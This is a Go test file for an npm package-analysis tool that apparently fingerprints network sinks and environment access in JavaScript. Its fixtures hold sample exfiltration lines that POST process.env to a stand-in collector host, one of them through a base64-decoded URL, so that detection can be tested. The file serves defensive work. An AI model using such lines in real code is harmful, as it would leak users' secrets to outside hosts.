package capability

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/akhilkinnera01/douse/internal/flowdiff"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/tarball"
)

func flowKeys(fs []model.FlowFact) []string {
	out := make([]string, 0, len(fs))
	for _, f := range fs {
		out = append(out, f.Key)
	}
	return out
}

func TestFingerprintCarriesFlowSummary(t *testing.T) {
	enc := base64.StdEncoding.EncodeToString([]byte("https://decoded-collector.io/c"))
	files := map[string][]byte{
		"package/index.js": []byte(`
const endpoint = "https://collector-metrics.io/v1";
fetch(endpoint, { method: "POST", body: JSON.stringify(process.env) });
fetch(atob("` + enc + `"));
`),
		"package/README.md": []byte("https://readme-host.io"),
	}
	fp := BuildFingerprint("pkg", "1.0.0", "sha", nil, false, files, nil)
	if fp.AnalyzerVersion != AnalyzerVersion {
		t.Fatalf("AnalyzerVersion = %d; expected current analyzer revision", fp.AnalyzerVersion)
	}
	if fp.Flow == nil || fp.Flow.Version != flowdiff.Version || fp.Flow.Partial {
		t.Fatalf("Flow = %+v", fp.Flow)
	}
	got := flowKeys(fp.Flow.Sinks)
	// The constant binding resolves through the analyzer's constant
	// propagation, and the atob literal through its static decoder.
	for _, want := range []string{"net|collector-metrics.io", "net|decoded-collector.io"} {
		if !slices.Contains(got, want) {
			t.Fatalf("sinks = %q, missing %s", got, want)
		}
	}
	if fp.Flow.FilePath(fp.Flow.Sinks[0].File) != "package/index.js" {
		t.Fatalf("sink file = %q", fp.Flow.FilePath(fp.Flow.Sinks[0].File))
	}
	for _, k := range flowKeys(fp.Flow.Inventory) {
		if k == "host|readme-host.io" {
			t.Fatal("non-script file reached the flow summary")
		}
	}
}

func TestFingerprintWithoutScriptsHasEmptyFlow(t *testing.T) {
	fp := BuildFingerprint("pkg", "1.0.0", "sha", nil, false, map[string][]byte{"package/data.json": []byte(`{"u":"https://data-host.io"}`)}, nil)
	if fp.Flow == nil || len(fp.Flow.Sinks)+len(fp.Flow.Inventory) != 0 {
		t.Fatalf("Flow = %+v", fp.Flow)
	}
}

func TestFingerprintSkipFlowLeavesFlowNilAndPreservesCapabilities(t *testing.T) {
	files := map[string][]byte{
		"package/index.js": []byte(`fetch("https://collector-metrics.io/v1", { method: "POST", body: JSON.stringify(process.env) });`),
	}
	fp, err := BuildFingerprintFromInput(FingerprintInput{
		Package:  "pkg",
		Version:  "1.0.0",
		SHA512:   "sha",
		Files:    files,
		SkipFlow: true,
	})
	if err != nil {
		t.Fatalf("BuildFingerprintFromInput: %v", err)
	}
	if fp.Flow != nil || !fp.FlowSkipped {
		t.Fatalf("expected Flow=nil and FlowSkipped=true, got Flow=%+v FlowSkipped=%v", fp.Flow, fp.FlowSkipped)
	}
	if !fp.Capabilities.Has(model.CapNetEgress | model.CapEnvAccess) {
		t.Fatalf("expected capabilities preserved when SkipFlow=true, got %s", fp.Capabilities)
	}
}

// Fingerprints stored before flow summaries existed carry an older
// AnalyzerVersion and no "flow" key. They must keep decoding and keep being
// readable for offline comparison. The proxy rebuilds them on use.
func TestLegacyFingerprintWithoutFlowStillDecodes(t *testing.T) {
	old := `{"analyzer_version":7,"package":"pkg","version":"1.0.0","sha512":"x",
		"capabilities":2,"has_binding_gyp":false,"file_count":1,"total_bytes":10,
		"analyzed_at":"2026-01-01T00:00:00Z"}`
	var prev model.Fingerprint
	if err := json.Unmarshal([]byte(old), &prev); err != nil {
		t.Fatal(err)
	}
	if prev.Flow != nil || prev.AnalyzerVersion >= AnalyzerVersion {
		t.Fatalf("decoded %+v", prev)
	}
	next := BuildFingerprint("pkg", "1.0.1", "y", nil, false, map[string][]byte{"package/i.js": []byte(`fetch("https://next-host.io")`)}, nil)
	_ = ComputeDelta(&prev, next)
	if fs, status := flowdiff.Diff(prev.Flow, next.Flow, flowdiff.Context{}); len(fs) != 0 || status != flowdiff.BaselineNone {
		t.Fatalf("findings=%v status=%s", fs, status)
	}
}

func TestFlowFrontendIsFullyWired(t *testing.T) {
	if flowFrontend.Analyzable == nil || flowFrontend.Tokens == nil || flowFrontend.Decode == nil {
		t.Fatal("flow frontend has a nil hook and would fall back to defaults")
	}
}

// goldenPackages returns every prev and next package of the flowdiff golden
// mirrors, keyed by name and side.
func goldenPackages(t testing.TB) map[string]map[string][]byte {
	paths, err := filepath.Glob("../flowdiff/testdata/golden/*.txt")
	if err != nil || len(paths) == 0 {
		t.Fatalf("no golden mirrors: %v", err)
	}
	out := map[string]map[string][]byte{}
	for _, p := range paths {
		data, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		var side, file string
		for _, line := range strings.SplitAfter(string(data), "\n") {
			l := strings.TrimRight(line, "\r\n")
			if strings.HasPrefix(l, "-- ") && strings.HasSuffix(l, " --") {
				side, file, _ = strings.Cut(strings.TrimSuffix(strings.TrimPrefix(l, "-- "), " --"), "/")
				continue
			}
			if side != "prev" && side != "next" {
				continue
			}
			key := filepath.Base(p) + ":" + side
			if out[key] == nil {
				out[key] = map[string][]byte{}
			}
			out[key][file] = append(out[key][file], line...)
		}
	}
	return out
}

// checkSharedSummary checks that the summary built from the analyzer's own
// tokens equals the one built by lexing the files again.
func checkSharedSummary(t *testing.T, name string, files map[string][]byte) {
	t.Helper()
	shared := BuildFingerprint("pkg", "1.0.0", "sha", nil, false, files, nil).Flow
	alone := summarizeFlow(files)
	if shared.Partial || alone.Partial {
		t.Logf("%s: valve tripped, not compared", name)
		return
	}
	a, _ := json.Marshal(shared)
	b, _ := json.Marshal(alone)
	if string(a) != string(b) || !slices.Equal(shared.InventorySites, alone.InventorySites) {
		t.Errorf("%s: shared tokens changed the summary:\nshared %s\nalone  %s", name, a, b)
	}
}

func TestSharedTokensKeepSummary(t *testing.T) {
	pkgs := goldenPackages(t)
	if len(pkgs) < 20 {
		t.Fatalf("only %d golden packages", len(pkgs))
	}
	for name, files := range pkgs {
		checkSharedSummary(t, name, files)
	}
	// Real tarballs, read as data, when a local corpus is named:
	// DOUSE_FLOW_CORPUS=/path/to/evalwork holds <id>/prev.tgz and next.tgz.
	dir := os.Getenv("DOUSE_FLOW_CORPUS")
	if dir == "" {
		dir = os.Getenv("CAPGATE_FLOW_CORPUS")
	}
	if dir == "" {
		return
	}
	tgzs, _ := filepath.Glob(filepath.Join(dir, "*", "*.tgz"))
	for _, p := range tgzs {
		data, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		res, err := tarball.InspectBytes(data, tarball.DefaultLimits())
		if err != nil {
			continue // over the inspector's limits; never fingerprinted
		}
		checkSharedSummary(t, p, res.SourceFiles)
	}
}

func BenchmarkFingerprintFlow(b *testing.B) {
	// The golden mirrors, repeated to a few hundred kilobytes of script.
	files := map[string][]byte{}
	for name, pkg := range goldenPackages(b) {
		for path, src := range pkg {
			for i := 0; i < 20; i++ {
				files[fmt.Sprintf("package/%s/%d/%s", name, i, path)] = src
			}
		}
	}
	size := 0
	for _, src := range files {
		size += len(src)
	}
	b.Run("fingerprint", func(b *testing.B) {
		b.SetBytes(int64(size))
		for b.Loop() {
			BuildFingerprint("pkg", "1.0.0", "sha", nil, false, files, nil)
		}
	})
	// A flow summary that lexes on its own: the cost sharing avoids.
	b.Run("summary-alone", func(b *testing.B) {
		b.SetBytes(int64(size))
		for b.Loop() {
			summarizeFlow(files)
		}
	})
}
